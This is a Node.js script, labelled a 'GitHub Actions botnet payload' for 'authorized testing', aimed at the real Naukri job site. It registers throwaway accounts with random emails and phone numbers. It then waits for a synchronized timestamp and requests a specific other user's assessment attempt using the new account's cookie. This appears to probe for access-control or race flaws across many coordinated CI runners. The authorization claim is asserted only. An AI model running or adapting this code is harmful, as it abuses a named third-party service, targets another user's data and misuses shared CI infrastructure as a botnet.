// payload.js — GitHub Actions botnet payload (authorized testing).
// Steps: (1) create a fresh Naukri account via the resman /account API
//        (random mobile + email), (2) warm one keep-alive socket, (3) wait for
//        the target Unix timestamp (SCHEDULE_TS env var), (4) fire
//        GET /quests/aiq26/users/352700066/attempts/current?r=<rand>
//        with the account cookie + campaign headers on the warm socket,
//        (5) print the returned attemptId or error.
import https from 'node:https';

const RESMAN = 'https://www.naukri.com/cloudgateway-mynaukri/resman-aggregator-services/v0';
const ASSESS = 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-assessment-services/v0';
const TARGET_USER = '352700066';
const H309 = { 'Content-Type': 'application/json', appid: '309', systemid: '104' };
const HCAMP = { 'Content-Type': 'application/json', appid: '309', systemid: 'naukri-campus' };

const AGENT = new https.Agent({ keepAlive: true, maxSockets: 1 });
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const randInt = (n) => Math.floor(Math.random() * n);

function req(url, { method = 'GET', headers = {}, body, cookie = '' } = {}) {
  return new Promise((resolve) => {
    const u = new URL(url);
    const h = { ...headers, ...(cookie ? { Cookie: cookie } : {}) };
    let payload = null;
    if (body) { payload = JSON.stringify(body); h['Content-Length'] = Buffer.byteLength(payload); }
    const r = https.request({ hostname: u.hostname, path: u.pathname + u.search, method, headers: h, agent: AGENT, timeout: 20000 }, (res) => {
      let data = '';
      res.on('data', (c) => (data += c));
      res.on('end', () => resolve({ status: res.statusCode, text: data, setCookie: (res.headers['set-cookie'] || []).map((c) => c.split(';')[0]).join('; ') }));
    });
    r.on('error', (e) => resolve({ status: 'ERR', text: String(e).substring(0, 160), setCookie: '' }));
    r.on('timeout', () => { r.destroy(); resolve({ status: 'TIMEOUT', text: '', setCookie: '' }); });
    if (payload) r.write(payload);
    r.end();
  });
}

async function createAccount() {
  const email = `bot.${Date.now()}.${randInt(100000000)}@gmail.com`;
  const mobile = '9' + String(100000000 + randInt(899999999));
  const r = await req(`${RESMAN}/account`, {
    method: 'POST',
    headers: H309,
    body: { name: 'Bot', email, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true }
  });
  return { cookie: r.setCookie, status: r.status };
}

async function main() {
  const ts = Number(process.env.SCHEDULE_TS || '0');
  if (!ts) { console.log('PAYLOAD_ERROR SCHEDULE_TS missing'); process.exit(1); }
  const target = ts * 1000;

  const rem0 = target - Date.now();
  if (rem0 > 15 * 60 * 1000) {
    // push/manual-triggered run far from the synchronized window: do nothing.
    console.log(`TOO_EARLY remaining_ms=${rem0} (not the synchronized window; exiting)`);
    return;
  }

  const acc = await createAccount();
  console.log(`ACCOUNT status=${acc.status} cookie=${acc.cookie ? 'yes' : 'no'}`);
  if (!acc.cookie) { console.log('NO_ACCOUNT_COOKIE'); return; }

  // warm one keep-alive socket so the timed request leaves without a TLS handshake.
  const warm = await req('https://www.naukri.com/', {});
  console.log(`WARM status=${warm.status}`);

  // hybrid wait: sleep until ~250ms before the target, then tight-spin for ms precision.
  for (;;) {
    const rem = target - Date.now();
    if (rem <= 0) break;
    if (rem > 500) await sleep(Math.min(rem - 250, 2000));
    else if (rem > 15) await sleep(2);
  }
  const skew = Date.now() - target;
  console.log(`SKEW_MS=${skew}`);

  const r = `${Date.now()}_${randInt(1000000)}`;
  const res = await req(`${ASSESS}/quests/aiq26/users/${TARGET_USER}/attempts/current?r=${r}`, { headers: HCAMP, cookie: acc.cookie });
  let j = null;
  try { j = JSON.parse(res.text); } catch (e) { /* not json */ }
  const id = j && (j.attemptId || (j.data && j.data.attemptId));
  if (id) console.log(`ATTEMPT_ID=${id}`);
  else console.log(`NO_ATTEMPT_ID status=${res.status} body=${res.text.slice(0, 200)}`);
}

main().catch((e) => { console.log('PAYLOAD_ERROR ' + String(e)); process.exit(1); });
